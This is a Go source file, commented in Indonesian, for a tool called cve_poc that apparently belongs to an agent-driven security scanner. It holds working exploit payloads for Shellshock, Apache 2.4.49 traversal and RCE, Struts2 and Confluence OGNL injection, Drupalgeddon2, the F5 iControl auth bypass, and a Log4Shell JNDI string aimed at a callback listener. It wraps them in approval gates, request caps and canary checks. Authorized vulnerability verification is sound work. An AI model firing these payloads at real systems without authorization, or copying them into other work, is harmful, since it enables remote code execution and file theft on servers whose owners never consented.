package tools

// cve_poc — verifikasi CVE bernama terhadap URL user lewat korpus PoC
// TETAP (T7). Melanjutkan rantai dari web_vuln_probe / http_probe /
// web_fuzz, atau URL langsung.
//
// EKSPLOITASI NATIVE, BOUNDED (DESIGN/SECURITY.md §8):
//   - RiskLevel=high → gate manifest M-A (persetujuan user per task).
//   - Korpus 11 check (10 CVE) TETAP (payload + matcher dibangun tool):
//     Log4Shell (OOB), Shellshock, Apache traversal/RCE, Struts2
//     (CVE-2017-5638 + S2-057), Confluence (CVE-2022-26134 + 22527),
//     Drupalgeddon2, F5 iControl (CVE-2022-1388), PAN-OS (CVE-2024-3400,
//     bukti tulis-baca file canary). TIDAK ADA eksekusi skrip eksploit
//     pihak ketiga (bukan metasploit/searchsploit); tidak ada relay
//     payload dari model — model hanya memilih CVE dari daftar korpus.
//   - Check CVE-2024-3400 (PAN-OS) membuktikan LANGKAH TULIS satu file
//     canary di webroot (404 → tulis → ≠404), diverifikasi canary kedua;
//     langkah eksekusi penuh via cron bersifat out-of-band dan TIDAK
//     dijalankan.
//   - Konfirmasi berlapis: baseline tanpa payload tidak boleh memuat
//     signature; payload mentah tidak boleh ter-echo; check berbasis
//     canary diverifikasi ulang dengan canary KEDUA independen; check
//     berbasis signature (file-read) diverifikasi ulang dengan varian
//     encoding kedua dan harus absen di baseline; check OOB hanya sah
//     bila listener mencatat koneksi masuk yang memuat canary
//     per-target di byte pertama.
//   - Pengecualian §8 "No C2": pendengar callback TRANSIEN (lihat oob.go)
//     — bind alamat yang diberikan user, hidup selama satu task, MENULIS
//     NOL BYTE ke klien, tanpa persistensi/tasking. Hanya untuk
//     konfirmasi JNDI-class blind.
//   - Cap request keras per target.

import (
	"context"
	"errors"
	"fmt"
	"io"
	"net/http"
	"net/url"
	"path/filepath"
	"sort"
	"strings"
	"time"

	"agent1337/internal/registry"
)

const (
	// cvePocMaxReqPerTarget: anggaran request per target. Biaya pass penuh
	// (TestCVEPocCapCoversFullPass menjaga sinkron):
	//
	//	baseline                                             = 1
	//	8 check in-band x (attempt + verifikasi)             = 16
	//	S2-057 flow (maks 2 langkah) x (attempt + verifikasi) = 4
	//	PAN-OS flow (3 langkah) x (attempt + verifikasi)     = 6
	//	Log4Shell OOB: UA + param                            = 2
	//	-----------------------------------------------------------
	//	total                                               = 29
	//
	// Cap 48 menyisakan ruang kepala. Cap membatasi trafik (anti-spam),
	// bukan menjamin enumerasi; urutan tetap (slice) → deterministik.
	cvePocMaxReqPerTarget = 48

	// cvePocMaxBody: potongan body respons yang dievaluasi matcher.
	cvePocMaxBody = 4096

	// cvePocPreviewLen: preview bukti di Detail/Extra row.
	cvePocPreviewLen = 500

	// cvePocOOBWait: tunggu listener mencatat koneksi per vektor OOB.
	cvePocOOBWait = 1500 * time.Millisecond
)

// cveReq satu request check: method, path (relatif ke root origin target,
// boleh memuat escape %xx yang diteruskan verbatim), query pre-encoded,
// header, dan body.
type cveReq struct {
	method string
	path   string
	query  string
	header map[string]string
	body   string
}

// cveCheck satu check CVE tetap dari korpus. oob=true → payload JNDI
// dibangun saat runtime dari alamat listener + canary per-target; build/
// match tidak dipakai.
type cveCheck struct {
	cve   string
	label string
	note  string
	oob   bool

	// build: request pertama (canary per-attempt). verifyBuild: request
	// verifikasi; nil = pakai build (verifikasi via canary kedua).
	build       func(canary string) cveReq
	verifyBuild func(canary string) cveReq

	// match: bukti di respons? (in-band; body sudah dipotong).
	match func(body string, hdr http.Header, canary string) (string, bool)

	// flow: check multi-langkah (mis. tulis-baca file PAN-OS). Bila
	// non-nil, build/verifyBuild/match tidak dipakai: flow menjalankan
	// seluruh urutan untuk satu canary dan mengembalikan bukti + status.
	// Verifikasi = flow kedua dengan canary baru (dua canary independen).
	// errExploitBudget dari flow = anggaran habis → skip jujur.
	flow func(ctx context.Context, c *vulnClient, target, canary string, used *int) (string, bool, error)

	// tokens: fragmen payload mentah — kemunculan di body (yang tidak ada
	// di baseline) = echo/debug → tolak.
	tokens []string

	// baseSig: signature yang sudah ada di baseline = halaman itu memang
	// memuatnya (mis. dokumentasi) → check di-skip jujur.
	baseSig []string
}

// cvePocCorpus: korpus TETAP — urutan tetap (determinisme). Check in-band
// dulu (tidak butuh listener), OOB terakhir.
var cvePocCorpus = []cveCheck{
	{
		cve: "CVE-2014-6271", label: "shellshock-ua",
		note:  "Bash env via User-Agent (() { :; };)",
		build: cveBuildShellshock, match: cveMatchShellshock,
		tokens: []string{"() { :; }"},
	},
	{
		cve: "CVE-2021-41773", label: "apache-traversal",
		note: "Apache 2.4.49 path traversal (.%2e/) — baca /etc/passwd",
		build: func(string) cveReq {
			return cveReq{method: "GET", path: "/cgi-bin/.%2e/.%2e/.%2e/.%2e/etc/passwd"}
		},
		// Verifikasi independen: varian encoding kedua (hex uppercase).
		verifyBuild: func(string) cveReq {
			return cveReq{method: "GET", path: "/cgi-bin/.%2E/.%2E/.%2E/.%2E/etc/passwd"}
		},
		match: cveMatchTraversal,
		tokens: []string{
			".%2e/", ".%2E/",
		},
		baseSig: []string{"root:"},
	},
	{
		cve: "CVE-2021-41773", label: "apache-rce",
		note: "Apache 2.4.49 mod_cgi /bin/sh via traversal",
		build: func(canary string) cveReq {
			return cveReq{
				method: "POST", path: "/cgi-bin/.%2e/.%2e/.%2e/.%2e/bin/sh",
				header: map[string]string{"Content-Type": "application/x-www-form-urlencoded"},
				body:   "echo Content-Type: text/plain; echo; echo " + canary + "; id",
			}
		},
		verifyBuild: func(canary string) cveReq {
			return cveReq{
				method: "POST", path: "/cgi-bin/.%2E/.%2E/.%2E/.%2E/bin/sh",
				header: map[string]string{"Content-Type": "application/x-www-form-urlencoded"},
				body:   "echo Content-Type: text/plain; echo; echo " + canary + "; id",
			}
		},
		match: cveMatchShellshock,
		tokens: []string{
			".%2e/", ".%2E/", "echo Content-Type",
		},
	},
	{
		cve: "CVE-2017-5638", label: "struts2-content-type",
		note: "Struts2 Jakarta multipart OGNL (Content-Type)",
		build: func(canary string) cveReq {
			ct := "%{(#nike='multipart/form-data').(#dm=@ognl.OgnlContext@DEFAULT_MEMBER_ACCESS).(#cmd='echo " + canary + "; id')" +
				"(#iswin=(@java.lang.System@getProperty('os.name').toLowerCase().contains('win')))." +
				"(#cmds=(#iswin?{'cmd.exe','/c',#cmd}:{'/bin/sh','-c',#cmd}))." +
				"(#p=new java.lang.ProcessBuilder(#cmds)).(#p.redirectErrorStream(true)).(#process=#p.start())." +
				"(#ros=(@org.apache.struts2.ServletActionContext@getResponse().getOutputStream()))." +
				"(@org.apache.commons.io.IOUtils@copy(#process.getInputStream(),#ros))}"
			return cveReq{method: "GET", path: "/", header: map[string]string{"Content-Type": ct}}
		},
		match: cveMatchShellshock,
		tokens: []string{
			"OgnlContext", "DEFAULT_MEMBER_ACCESS", "ProcessBuilder",
		},
	},
	{
		cve: "CVE-2022-26134", label: "confluence-ognl",
		note: "Confluence OGNL via path — output di header X-Cmd-Response",
		build: func(canary string) cveReq {
			// ${(#a=@org.apache.commons.io.IOUtils@toString(@java.lang.Runtime@getRuntime().exec('id').getInputStream())).(#b=@org.apache.struts2.ServletActionContext@getResponse().setHeader('X-Cmd-Response','<canary>'+#a))}/
			expr := "%24%7B%28%23a%3D%40org.apache.commons.io.IOUtils%40toString%28%40java.lang.Runtime%40getRuntime%28%29.exec%28%27id%27%29.getInputStream%28%29%29%29." +
				"%28%23b%3D%40org.apache.struts2.ServletActionContext%40getResponse%28%29.setHeader%28%27X-Cmd-Response%27%2C%27" +
				canary + "%27%2B%23a%29%29%7D/"
			return cveReq{method: "GET", path: "/" + expr}
		},
		match: cveMatchConfluence,
		tokens: []string{
			"%40java.lang.Runtime%40", "setHeader%28%27X-Cmd-Response",
		},
	},
	{
		cve: "CVE-2018-7600", label: "drupalgeddon2",
		note: "Drupal #post_render exec (form POST)",
		build: func(canary string) cveReq {
			return cveReq{
				method: "POST", path: "/user/register",
				query:  "element_parents=account/mail/%23value&ajax_form=1&_wrapper_format=drupal_ajax",
				header: map[string]string{"Content-Type": "application/x-www-form-urlencoded"},
				body: "form_id=user_register_form&_drupal_ajax=1&mail[#post_render][]=exec&mail[#type]=markup&mail[#markup]=" +
					url.QueryEscape("echo "+canary+"; id"),
			}
		},
		match: cveMatchShellshock,
		tokens: []string{
			"#post_render", "mail[#markup]",
		},
	},
	{
		cve: "CVE-2022-1388", label: "f5-icontrol",
		note: "F5 BIG-IP iControl REST auth bypass → util/bash (commandResult)",
		build: func(canary string) cveReq {
			return cveReq{
				method: "POST", path: "/mgmt/tm/util/bash",
				header: map[string]string{
					// Trik bypass: Connection menyelundupkan X-F5-Auth-Token
					// (nilai dummy) + Basic admin: — kredensial tidak
					// divalidasi saat token hadir lewat Connection.
					"Connection":      "keep-alive, X-F5-Auth-Token",
					"X-F5-Auth-Token": "a",
					"Authorization":   "Basic YWRtaW46", // base64("admin:")
					"Content-Type":    "application/json",
				},
				body: `{"command":"run","utilCmdArgs":"-c 'echo ` + canary + `; id'"}`,
			}
		},
		match: cveMatchF5,
		// tokens sengaja kosong: respons SAH juga memuat utilCmdArgs (echo
		// argumen perintah), jadi gerbang anti-echo berbasis token tidak
		// bisa dipakai — matcher sendiri mensyaratkan commandResult +
		// canary + output `id` yang tidak bisa dipalsukan echo polos.
	},
	{
		cve: "CVE-2024-3400", label: "panos-hipreport",
		note: "PAN-OS GlobalProtect SESSID traversal — bukti tulis file canary (404 → tulis → ≠404)",
		// Check multi-langkah: GET (harus 404) → POST tulis via SESSID →
		// GET (≠404). Verifikasi = urutan penuh dengan canary kedua.
		flow: cveFlowPanOS,
	},
	{
		cve: "CVE-2018-11776", label: "struts2-s2-057",
		note: "Struts2 S2-057 namespace OGNL — dua keluarga bootstrap (2.3.x _memberAccess / 2.5.x DEFAULT_MEMBER_ACCESS)",
		// Dua keluarga payload TIDAK ekuivalen (beda versi Struts), jadi
		// bukan build/verifyBuild: flow mencoba keduanya berurutan per
		// canary; verifikasi = flow kedua dengan canary baru (keluarga
		// yang sama harus mengeksekusi ulang).
		flow: cveFlowS2057,
	},
	{
		cve: "CVE-2023-22527", label: "confluence-text-inline",
		note: "Confluence text-inline.vm OGNL (label breakout, output di header X-Cmd-Response)",
		// Execute.exec hanya memakai argumen PERTAMA sebagai SATU string
		// untuk Runtime.exec (tanpa shell) — PoC publik mengeksekusi satu
		// perintah polos ({'whoami'}). Bukti: canary dikonkatenasi di
		// OGNL dengan output `id` dari Execute ({"id"}) — bukan perintah
		// gabungan (yang akan gagal tanpa shell).
		build: func(canary string) cveReq {
			label := `\u0027+#request\u005b\u0027.KEY_velocity.struts2.context\u0027\u005d.internalGet(\u0027ognl\u0027).findValue(#parameters.x,{})+\u0027`
			poc := "@org.apache.struts2.ServletActionContext@getResponse().setHeader('X-Cmd-Response','" + canary +
				" '+(new freemarker.template.utility.Execute()).exec({\"id\"}))"
			return cveReq{
				method: "POST", path: "/template/aui/text-inline.vm",
				header: map[string]string{"Content-Type": "application/x-www-form-urlencoded"},
				body:   url.Values{"label": {label}, "x": {poc}}.Encode(),
			}
		},
		// Verifikasi independen: varian label kedua (bootstrap get() ala
		// nuclei + param `poc`), teknik breakout berbeda dari build.
		verifyBuild: func(canary string) cveReq {
			label := `aaa\u0027+#request.get(\u0027.KEY_velocity.struts2.context\u0027).internalGet(\u0027ognl\u0027).findValue(#parameters.poc[0],{})+\u0027`
			poc := "@org.apache.struts2.ServletActionContext@getResponse().setHeader('X-Cmd-Response','" + canary +
				" '+(new freemarker.template.utility.Execute()).exec({\"id\"}))"
			return cveReq{
				method: "POST", path: "/template/aui/text-inline.vm",
				header: map[string]string{"Content-Type": "application/x-www-form-urlencoded"},
				body:   url.Values{"label": {label}, "poc": {poc}}.Encode(),
			}
		},
		match: cveMatchConfluence,
		tokens: []string{
			"text-inline.vm", "findValue", "KEY_velocity.struts2.context", "setHeader",
		},
	},
	{
		cve: "CVE-2021-44228", label: "log4shell-jndi", oob: true,
		note:   "Log4Shell ${jndi:ldap://...} via UA + query param (OOB)",
		tokens: []string{"${jndi:", "ldap://"},
	},
}

// cvePocAliases: id CVE alternatif untuk check yang sama.
var cvePocAliases = map[string]string{
	"CVE-2021-42013": "CVE-2021-41773",
}

// cvePocNames: id CVE unik korpus, terurut (untuk pesan error + validasi).
func cvePocNames() []string {
	seen := map[string]bool{}
	var out []string
	for _, c := range cvePocCorpus {
		if seen[c.cve] {
			continue
		}
		seen[c.cve] = true
		out = append(out, c.cve)
	}
	sort.Strings(out)
	return out
}

// cvePocFilter mem-parsing param `cves`: kosong = semua korpus; id tak
// dikenal = error keras; case-insensitive; alias dinormalisasi; duplikat
// dibuang. Murni supaya bisa di-fuzz.
func cvePocFilter(raw string) (map[string]bool, error) {
	known := cvePocNames()
	want := map[string]bool{}
	if strings.TrimSpace(raw) == "" {
		for _, k := range known {
			want[k] = true
		}
		return want, nil
	}
	valid := map[string]bool{}
	for _, k := range known {
		valid[k] = true
	}
	for _, name := range splitCommaList(raw) {
		up := strings.ToUpper(name)
		if alias, ok := cvePocAliases[up]; ok {
			up = alias
		}
		if !valid[up] {
			return nil, fmt.Errorf("CVE %q tidak dikenal (korpus: %s)", name, strings.Join(known, ","))
		}
		want[up] = true
	}
	if len(want) == 0 {
		for _, k := range known {
			want[k] = true
		}
	}
	return want, nil
}

// CVEPoc membuat tool `cve_poc`.
func CVEPoc() *registry.Tool {
	return &registry.Tool{
		Name:        "cve_poc",
		Version:     "1.0.0",
		Category:    "web",
		Kind:        registry.KindScanner,
		RiskLevel:   registry.RiskHigh,
		InputKind:   registry.InputNetwork,
		MitreID:     "T1190",
		MitreName:   "Exploit Public-Facing Application",
		ChainStates: []string{"confirmed"},
		MaxTargets:  exploitMaxTargets,
		Description: "Verify named CVEs on user-approved URLs with an embedded fixed corpus of 11 PoC checks (10 CVEs: CVE-2021-44228 Log4Shell via OOB callback, CVE-2014-6271 Shellshock, CVE-2021-41773/42013 Apache traversal+RCE, CVE-2017-5638 Struts2, CVE-2018-11776 Struts2 S2-057, CVE-2022-26134 + CVE-2023-22527 Confluence, CVE-2018-7600 Drupalgeddon2, CVE-2022-1388 F5 iControl, CVE-2024-3400 PAN-OS) using fixed tool-built payloads and recon-only proof commands (id). Canary-based hits are re-verified with a second independent canary; file-read hits with a second encoding variant; OOB hits require the transient callback listener to record an inbound connection carrying the per-target canary (it writes nothing back). The PAN-OS check proves only the file-write step (one canary-named file in the webroot, 404 -> written -> not-404); the cron RCE step is out-of-band and not performed. No third-party exploit scripts; hard request cap per target. Requires user approval.",
		Params: []registry.Param{
			{Name: "targets", Type: registry.ParamURL, Required: true,
				Description: "Target URL(s) at the application root, http(s)://host/ (user-defined targets only); checks are sent relative to the origin root; may reference a previous task with task:<task_id>"},
			{Name: "cves", Type: registry.ParamString, Default: "",
				Description: "Comma-separated subset of the corpus: CVE-2021-44228,CVE-2014-6271,CVE-2021-41773,CVE-2017-5638,CVE-2018-11776,CVE-2022-26134,CVE-2023-22527,CVE-2018-7600,CVE-2022-1388,CVE-2024-3400 (alias: CVE-2021-42013). Default: all ten"},
			{Name: "callback", Type: registry.ParamString, Default: "",
				Description: "Bind address for the transient OOB listener as literal IP:port the TARGET can reach (e.g. 192.168.1.10:1389); 0.0.0.0/:: rejected. Required for the Log4Shell check; without it OOB checks are skipped with a note"},
			{Name: "timeout_ms", Type: registry.ParamInt, Default: int64(8000), Min: i64(500), Max: i64(30000),
				Description: "Per-request timeout in milliseconds"},
		},
		Run: runCVEPoc,
	}
}

// cvePocResult satu baris artifact cve_poc.jsonl.
type cvePocResult struct {
	Target    string `json:"target"`
	CVE       string `json:"cve,omitempty"`
	Check     string `json:"check,omitempty"`
	Technique string `json:"technique,omitempty"`
	Remote    string `json:"remote_addr,omitempty"`
	Evidence  string `json:"evidence,omitempty"`
	Requests  int    `json:"requests"`
	Note      string `json:"note,omitempty"`
}

type cvePocOutcome struct {
	// results: satu baris artifact per check terkonfirmasi; target bisa
	// kena >1 CVE. Tanpa konfirmasi → satu baris catatan.
	results  []cvePocResult
	rows     []registry.Row
	counters map[string]int64
	samples  []string
}

func runCVEPoc(ctx context.Context, in registry.Input, ev registry.Emitter) (registry.Output, error) {
	urls, err := exploitTargets(in.Params, ev)
	if err != nil {
		return registry.Output{}, err
	}
	if len(urls) == 0 {
		return registry.Output{}, fmt.Errorf("targets kosong")
	}
	cveFilter, err := cvePocFilter(strParam(in.Params, "cves", ""))
	if err != nil {
		return registry.Output{}, err
	}

	timeoutMs := intParam(in.Params, "timeout_ms", 8000)
	if timeoutMs < 500 {
		timeoutMs = 500
	}
	if timeoutMs > 30000 {
		timeoutMs = 30000
	}
	client := newExploitClient()
	client.h.Timeout = time.Duration(timeoutMs) * time.Millisecond

	// Listener OOB: dibind HANYA bila user memberi `callback`; divalidasi
	// sebelum satu request pun dikirim. Hidup selama task, ditutup defer.
	callback := strings.TrimSpace(strParam(in.Params, "callback", ""))
	var ln *oobListener
	oobNote := "callback tidak diberikan — check OOB (Log4Shell) dilewati"
	if callback != "" {
		// Canary listener kosong: atribusi per-target lewat HitContaining
		// dengan canary masing-masing target.
		ln, err = newOOBListener(ctx, callback, "")
		if err != nil {
			return registry.Output{}, err
		}
		defer ln.Close()
		oobNote = fmt.Sprintf("listener OOB aktif di %s (bind alamat user, menulis nol byte, hidup hanya selama task ini)", ln.Addr())
	}

	counters := map[string]int64{}
	var results []cvePocResult
	var samples []string
	for i, target := range urls {
		if err := ctx.Err(); err != nil {
			return registry.Output{}, fmt.Errorf("dibatalkan")
		}
		ev.Progress(int64(i), int64(len(urls)))
		oc := cvePocOne(ctx, client, target, cveFilter, ln)
		for k, v := range oc.counters {
			counters[k] += v
			ev.Counter(k, v)
		}
		for _, r := range oc.rows {
			ev.Row(r)
		}
		results = append(results, oc.results...)
		for _, s := range oc.samples {
			if len(samples) < 20 {
				samples = append(samples, s)
			}
		}
	}
	ev.Progress(1, 1)

	if len(samples) == 0 {
		samples = append(samples, "tidak ada CVE yang terkonfirmasi")
	}

	notes := []string{
		"Eksploitasi BOUNDED: korpus 11 check (10 CVE) TETAP (payload + matcher dibangun tool) — tanpa skrip eksploit pihak ketiga, tanpa relay payload dari model",
		fmt.Sprintf("cap keras %d request/target, %d target — server kebal berhenti saat cap", cvePocMaxReqPerTarget, exploitMaxTargets),
		"check dikirim relatif ke root origin target (mis. /cgi-bin/..., /user/register) — pilih URL root aplikasi sebagai target",
		"konfirmasi in-band: baseline tidak memuat signature, payload mentah tidak ter-echo, hit berbasis canary diverifikasi canary KEDUA independen, hit file-read diverifikasi varian encoding kedua",
		"konfirmasi flow (PAN-OS, S2-057): urutan penuh dijalankan ulang dengan canary kedua — bukti harus reproducible per canary",
		"check PAN-OS CVE-2024-3400 hanya membuktikan langkah TULIS satu file canary (404 → tulis → ≠404); eksekusi penuh via cron out-of-band, tidak dijalankan",
		"konfirmasi OOB (Log4Shell): listener mencatat koneksi masuk yang memuat canary per-target di byte pertama; koneksi connect-only tidak pernah lolos",
		oobNote,
	}

	var artifacts []registry.ArtifactRef
	if in.Workdir != "" {
		path := filepath.Join(in.Workdir, "cve_poc.jsonl")
		if err := writeJSONL(path, results); err != nil {
			ev.Log("warn", "gagal menulis cve_poc.jsonl: "+err.Error())
		} else {
			artifacts = append(artifacts, exploitArtifactRef(in.Workdir, "cve_poc.jsonl", len(results)))
		}
	}

	return registry.Output{
		Summary: registry.SummarySpec{
			Tool: "cve_poc", Status: "ok",
			Counters: counters,
			Samples:  samples,
			Notes:    notes,
		},
		Artifacts: artifacts,
	}, nil
}

// cvePocOne memproses satu target: baseline → check korpus (subset) →
// konfirmasi berlapis. Deterministik: urutan check tetap (slice).
func cvePocOne(ctx context.Context, c *vulnClient, target string, cveFilter map[string]bool, ln *oobListener) cvePocOutcome {
	oc := cvePocOutcome{counters: map[string]int64{}}
	used := 0
	notes := []string{}
	note := func(msg string) {
		notes = append(notes, msg)
	}
	result := func() cvePocResult {
		return cvePocResult{Target: target, Requests: used, Note: strings.Join(notes, "; ")}
	}
	fail := func(msg string) cvePocOutcome {
		oc.counters["errors"]++
		oc.rows = append(oc.rows, registry.Row{Target: target, State: "error", Detail: sanitizeDetail(msg)})
		oc.results = append(oc.results, cvePocResult{Target: target, Requests: used, Note: msg})
		return oc
	}

	// Baseline: respons tanpa payload (root). Signature yang sudah ada di
	// sini = halaman memang memuatnya → check terkait di-skip jujur.
	_, _, base, err := cveFetch(ctx, c, target, cveReq{method: "GET", path: "/"}, &used)
	if err != nil {
		return fail("baseline tidak dapat diambil (target mati/timeout?)")
	}

	confirmed, exhausted := false, false
	for ci := range cvePocCorpus {
		chk := &cvePocCorpus[ci]
		if !cveFilter[chk.cve] {
			continue
		}
		if cveBaseGated(chk, base) {
			oc.counters["baseline_gated"]++
			continue
		}

		if chk.oob {
			if ln == nil {
				oc.counters["oob_skipped"]++
				continue
			}
			ok, remote := cvePocOOB(ctx, c, target, chk, ln, &used)
			if !ok {
				continue
			}
			confirmed = true
			oc.counters["confirmed"]++
			ev := fmt.Sprintf("listener mencatat koneksi dari %s yang memuat canary per-target di byte pertama — JNDI dieksekusi dan resolve ke callback", remote)
			oc.samples = append(oc.samples, fmt.Sprintf("confirmed %s @ %s (check=%s technique=oob)", chk.cve, target, chk.label))
			oc.rows = append(oc.rows, registry.Row{
				Target: target, State: "confirmed",
				Detail: sanitizeDetail(fmt.Sprintf("%s (%s): %s", chk.cve, chk.label, ev)),
				Extra:  extraJSON(map[string]any{"cve": chk.cve, "check": chk.label, "technique": "oob", "remote_addr": remote}),
			})
			oc.results = append(oc.results, cvePocResult{
				Target: target, CVE: chk.cve, Check: chk.label, Technique: "oob",
				Remote: remote, Evidence: ev, Requests: used,
			})
			continue
		}

		// Check multi-langkah (flow): seluruh urutan dijalankan untuk
		// canary pertama; verifikasi = urutan penuh dengan canary kedua.
		if chk.flow != nil {
			canary1 := exploitCanary()
			ev1, hit1, err1 := chk.flow(ctx, c, target, canary1, &used)
			if errors.Is(err1, errExploitBudget) {
				exhausted = true
				break
			}
			if err1 != nil || !hit1 {
				continue
			}
			canary2 := exploitCanary()
			ev2, hit2, err2 := chk.flow(ctx, c, target, canary2, &used)
			if errors.Is(err2, errExploitBudget) {
				exhausted = true
				oc.counters["unverified_hits"]++
				note(fmt.Sprintf("%s: verifikasi terpotong anggaran request — hit tidak dilaporkan", chk.cve))
				break
			}
			if err2 != nil {
				oc.counters["unverified_hits"]++
				note(fmt.Sprintf("%s: hit pertama tidak bisa diverifikasi (request kedua gagal)", chk.cve))
				continue
			}
			if !hit2 {
				oc.counters["unverified_hits"]++
				note(fmt.Sprintf("%s: hit pertama gugur verifikasi kedua — tidak dilaporkan", chk.cve))
				continue
			}
			confirmed = true
			oc.counters["confirmed"]++
			ev := fmt.Sprintf("verifikasi kedua juga lolos (%s); bukti: %s", chk.note, ev2)
			oc.samples = append(oc.samples, fmt.Sprintf("confirmed %s @ %s (check=%s technique=flow)", chk.cve, target, chk.label))
			oc.rows = append(oc.rows, registry.Row{
				Target: target, State: "confirmed",
				Detail: sanitizeDetail(fmt.Sprintf("%s (%s): %s", chk.cve, chk.label, ev)),
				Extra:  extraJSON(map[string]any{"cve": chk.cve, "check": chk.label, "technique": "flow", "evidence": ev1}),
			})
			oc.results = append(oc.results, cvePocResult{
				Target: target, CVE: chk.cve, Check: chk.label, Technique: "flow",
				Evidence: ev, Requests: used,
			})
			continue
		}

		// Check in-band: attempt → verifikasi (canary baru / varian
		// encoding kedua) — dua-duanya harus match.
		canary1 := exploitCanary()
		_, hdr1, body1, err1 := cveFetch(ctx, c, target, chk.build(canary1), &used)
		if errors.Is(err1, errExploitBudget) {
			exhausted = true
			break
		}
		if err1 != nil {
			continue
		}
		ev1, hit1 := cveMatchInBand(chk, body1, hdr1, base, canary1)
		if !hit1 {
			continue
		}
		canary2 := exploitCanary()
		vbuild := chk.verifyBuild
		if vbuild == nil {
			vbuild = chk.build
		}
		_, hdr2, body2, err2 := cveFetch(ctx, c, target, vbuild(canary2), &used)
		if errors.Is(err2, errExploitBudget) {
			exhausted = true
			oc.counters["unverified_hits"]++
			note(fmt.Sprintf("%s: verifikasi terpotong anggaran request — hit tidak dilaporkan", chk.cve))
			break
		}
		if err2 != nil {
			oc.counters["unverified_hits"]++
			note(fmt.Sprintf("%s: hit pertama tidak bisa diverifikasi (request kedua gagal)", chk.cve))
			continue
		}
		ev2, hit2 := cveMatchInBand(chk, body2, hdr2, base, canary2)
		if !hit2 {
			oc.counters["unverified_hits"]++
			note(fmt.Sprintf("%s: hit pertama gugur verifikasi kedua — tidak dilaporkan", chk.cve))
			continue
		}
		confirmed = true
		oc.counters["confirmed"]++
		ev := fmt.Sprintf("verifikasi kedua juga lolos (%s); bukti: %s", chk.note, ev2)
		oc.samples = append(oc.samples, fmt.Sprintf("confirmed %s @ %s (check=%s technique=in_band)", chk.cve, target, chk.label))
		oc.rows = append(oc.rows, registry.Row{
			Target: target, State: "confirmed",
			Detail: sanitizeDetail(fmt.Sprintf("%s (%s): %s", chk.cve, chk.label, ev)),
			Extra:  extraJSON(map[string]any{"cve": chk.cve, "check": chk.label, "technique": "in_band", "evidence": ev1}),
		})
		oc.results = append(oc.results, cvePocResult{
			Target: target, CVE: chk.cve, Check: chk.label, Technique: "in_band",
			Evidence: ev, Requests: used,
		})
	}

	if exhausted {
		note("anggaran request habis sebelum semua check selesai — cakupan terbatas")
	}
	if !confirmed {
		note("tidak ada CVE dari korpus yang terkonfirmasi pada target ini")
		oc.results = append(oc.results, result())
	} else {
		// Baris artifact terakhir per target membawa catatan agregat.
		oc.results[len(oc.results)-1].Note = strings.Join(notes, "; ")
	}
	return oc
}

// cveBaseGated: signature check sudah ada di baseline → check di-skip
// (halaman memang memuat token itu; bukan bukti eksploitasi).
func cveBaseGated(chk *cveCheck, baseline string) bool {
	for _, s := range chk.baseSig {
		if exploitIndexFold(baseline, strings.ToLower(s)) >= 0 {
			return true
		}
	}
	return false
}

// cveMatchInBand: matcher check in-band dengan gerbang anti-echo.
func cveMatchInBand(chk *cveCheck, body string, hdr http.Header, baseline, canary string) (string, bool) {
	if exploitTokensReflected(body, chk.tokens, baseline) {
		return "", false
	}
	return chk.match(body, hdr, canary)
}

// cvePocOOB menjalankan check OOB: payload JNDI di UA + query param,
// lalu menunggu listener mencatat koneksi yang memuat canary per-target.
func cvePocOOB(ctx context.Context, c *vulnClient, target string, chk *cveCheck, ln *oobListener, used *int) (bool, string) {
	canary := exploitCanary()
	jndi := "${jndi:ldap://" + ln.Addr() + "/" + canary + "}"

	// Dua vektor: UA dan query param. Payload mentah yang ter-echo bukan
	// bukti eksekusi JNDI — jangan menunggu listener untuk vektor itu.
	reqs := []cveReq{
		{method: "GET", path: "/", header: map[string]string{"User-Agent": jndi}},
		{method: "GET", path: "/", query: "q=" + url.QueryEscape(jndi)},
	}
	for _, req := range reqs {
		_, _, body, err := cveFetch(ctx, c, target, req, used)
		if errors.Is(err, errExploitBudget) {
			return false, ""
		}
		if err != nil {
			continue
		}
		if exploitTokensReflected(body, chk.tokens, "") {
			continue
		}
		if ok, remote := oobWaitCanary(ctx, ln, canary, cvePocOOBWait); ok {
			return true, remote
		}
	}
	return false, ""
}

// oobWaitCanary menunggu listener mencatat koneksi yang memuat canary
// (atribusi per-target), atau ctx selesai.
func oobWaitCanary(ctx context.Context, ln *oobListener, canary string, wait time.Duration) (bool, string) {
	deadline := time.Now().Add(wait)
	for {
		if h, ok := ln.HitContaining(canary); ok {
			return true, h.RemoteAddr
		}
		if time.Now().After(deadline) {
			return false, ""
		}
		select {
		case <-ctx.Done():
			return false, ""
		case <-time.After(50 * time.Millisecond):
		}
	}
}

// cveFetch mengirim satu request check ke origin target, dihitung
// anggaran. Path boleh memuat escape %xx (diteruskan verbatim via
// RawPath); query dipakai apa adanya (sudah pre-encoded).
func cveFetch(ctx context.Context, c *vulnClient, target string, req cveReq, used *int) (int, http.Header, string, error) {
	if *used >= cvePocMaxReqPerTarget {
		return 0, nil, "", errExploitBudget
	}
	u, err := url.Parse(target)
	if err != nil {
		return 0, nil, "", err
	}
	if req.path != "" {
		if dec, derr := url.PathUnescape(req.path); derr == nil {
			u.Path = dec
			if dec != req.path {
				u.RawPath = req.path // pertahankan encoding asli (%2e/%2E dst.)
			} else {
				u.RawPath = ""
			}
		} else {
			u.Path = req.path
			u.RawPath = ""
		}
	}
	u.RawQuery = req.query
	(*used)++
	return c.doReq(ctx, u.String(), req.method, req.header, req.body)
}

// doReq satu request HTTP dengan method/header/body eksplisit; UA tool
// selalu dipasang (override oleh header check bila ada). Body dipotong
// cvePocMaxBody.
func (c *vulnClient) doReq(ctx context.Context, rawurl, method string, header map[string]string, body string) (int, http.Header, string, error) {
	var rd io.Reader
	if body != "" {
		rd = strings.NewReader(body)
	}
	req, err := http.NewRequestWithContext(ctx, method, rawurl, rd)
	if err != nil {
		return 0, nil, "", err
	}
	ua := c.ua
	if ua == "" {
		ua = "Agent1337-vulnprobe/1.2"
	}
	req.Header.Set("User-Agent", ua)
	for k, v := range header {
		req.Header.Set(k, v)
	}
	resp, err := c.h.Do(req)
	if err != nil {
		return 0, nil, "", err
	}
	defer resp.Body.Close()
	b, _ := io.ReadAll(io.LimitReader(resp.Body, cvePocMaxBody))
	return resp.StatusCode, resp.Header, string(b), nil
}

// cveBuildShellshock: header UA dieksekusi shell (CVE-2014-6271).
func cveBuildShellshock(canary string) cveReq {
	return cveReq{
		method: "GET", path: "/",
		header: map[string]string{"User-Agent": "() { :; }; echo " + canary + "; id"},
	}
}

// cveMatchShellshock: canary + signature id di body, bentuk perintah
// mentah tidak muncul. Dipakai juga untuk check RCE lain yang
